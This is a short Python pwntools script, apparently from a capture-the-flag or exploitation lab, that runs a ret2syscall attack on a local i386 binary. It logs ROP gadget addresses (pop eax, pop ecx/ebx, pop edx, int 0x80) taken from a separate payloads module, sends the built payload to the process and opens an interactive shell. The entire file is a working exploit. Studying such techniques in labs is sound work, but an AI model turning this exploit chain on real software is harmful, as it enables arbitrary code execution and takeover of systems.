#!/usr/bin/env python3
"""ret2syscall: assemble an execve syscall from pop-register gadgets and int 0x80."""
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2SYSCALL_TARGET
    payload = payloads.build_ret2syscall()
    log.info("target=%s payload=%d bytes", target, len(payload))
    log.info("pop eax; ret       %#x", payloads.RET2SYSCALL_POP_EAX_RET)
    log.info("pop ecx; pop ebx; ret %#x", payloads.RET2SYSCALL_POP_ECX_EBX_RET)
    log.info("pop edx; ret       %#x", payloads.RET2SYSCALL_POP_EDX_RET)
    log.info("int 0x80           %#x", payloads.RET2SYSCALL_INT80)
    sh = process([str(target)])
    sh.sendline(payload)
    sh.interactive()


if __name__ == "__main__":
    main()
